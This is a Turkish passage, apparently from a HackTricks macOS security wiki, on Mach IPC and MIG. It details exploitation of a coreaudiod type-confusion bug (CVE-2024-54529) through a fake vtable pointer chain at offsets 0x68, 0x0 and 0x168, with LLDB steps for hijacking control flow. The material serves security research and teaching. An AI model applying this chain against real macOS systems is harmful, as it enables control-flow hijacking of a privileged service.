Bu **iletişimin nasıl çalıştığı** ve **nasıl savunmasız olabileceği** hakkında daha fazla bilgi için şunlara göz atın:


{{#ref}}
macos-xpc/
{{#endref}}

## <span class="translation-source-anchor" id="mig---mach-interface-generator"></span>MIG - Mach Arayüz Oluşturucusu

MIG, Mach IPC kodu oluşturma sürecini **basitleştirmek** için oluşturuldu. Bunun nedeni, RPC programlamasında yapılan işlerin çoğunun aynı eylemleri içermesidir (bağımsız değişkenleri paketleme, mesajı gönderme, sunucudaki verileri paketten çıkarma...).

MIC, temel olarak verilen bir tanıma (IDL - Arayüz Tanımlama Dili) göre sunucunun ve istemcinin iletişim kurması için gereken kodu **oluşturur** . Oluşturulan kod çirkin olsa bile geliştiricinin yalnızca bu kodu içe aktarması yeterlidir; böylece kendi kodu öncekinden çok daha basit olur.

Daha fazla bilgi için şuraya göz atın:


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>MIG işleyici türü karışıklığı -> sahte vtable işaretçisi zinciri ele geçirme

Bir MIG işleyicisi **Mach mesajıyla sağlanan bir kimliği kullanarak bir C++ nesnesi getirir** (ör. dahili bir Object Map’ten) ve ardından **gerçek dinamik türü doğrulamadan belirli bir somut tür olduğunu varsayarsa**, sonraki sanal çağrılar saldırganın denetimindeki işaretçiler üzerinden yönlendirilebilir. `coreaudiod`’un `com.apple.audio.audiohald` hizmetinde (CVE-2024-54529), `_XIOContext_Fetch_Workgroup_Port` aramayla bulunan `HALS_Object` nesnesini bir `ioct` olarak kullandı ve şu yolla bir vtable çağrısı gerçekleştirdi:<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

`rax` **birden fazla işaretçi başvurusu** sonucunda elde edildiğinden, istismar tek bir üzerine yazma yerine yapılandırılmış bir işaretçi zinciri gerektirir. İşe yarayan bir düzen:

1. **Türü karıştırılmış yığın nesnesine** (`ioct` olarak ele alınır) saldırganın denetimindeki belleğe işaret eden **+0x68 konumunda bir işaretçi** yerleştirin.
2. Bu denetlenen belleğe, **+0x0 konumunda** **sahte bir vtable**’a işaret eden bir işaretçi yerleştirin.
3. Sahte vtable’a **+0x168 konumunda çağrı hedefini** yazın; böylece işleyici, `[rax+0x168]` başvurusunu çözümlediğinde saldırganın seçtiği koda atlar.

Conceptually:

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>Gadget’ı belirlemek için LLDB ile inceleme

1. **Hata veren işleyicide** (veya `mach_msg`/`dispatch_mig_server` üzerinde) durma noktası belirleyin ve yönlendirme zincirini doğrulamak için çökme durumunu tetikleyin (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. Çökme karesinde, **dolaylı çağrı yuvasının uzaklığını** yakalamak için ayrıştırmayı inceleyin (`call qword ptr [rax + 0x168]`).
3. `rdi`’nin (taban nesnesi) ve `rax`’ın (vtable işaretçisi) nereden geldiğini ve yukarıdaki uzaklıklara denetlenen verilerle erişilip erişilemeyeceğini doğrulamak için yazmaçları/belleği inceleyin.
4. Tür karışıklığını Mach hizmeti içinde güvenilir bir kontrol akışı ele geçirmeye dönüştürmek için yığın düzenini **0x68 -> 0x0 -> 0x168** zincirine göre şekillendirin.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Mach Bağlantı Noktaları – Darling Belgeleri](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [macOS’te kod enjeksiyonu – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – uzak bir Mach görevine dlopen ile dylib enjeksiyonu (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Herkes aynı anda konuşmasın: Denetim belirteci sahteciliğiyle macOS’te ayrıcalık yükseltme – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (Mach mesajı yapıları ve bayrakları)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (bağlantı noktası işlemleri MIG arayüzü)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, iş parçacığı/görev bağlantı noktası işlemleri)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – MIT Darwin XNU kılavuzu](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Project Zero – Ses Bariyeri 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [processor_set_tasks() işlevinin çekirdek belleğine erişim güvenlik açığı hakkında – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (bağlantı noktası hakları ve iç yapılar)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
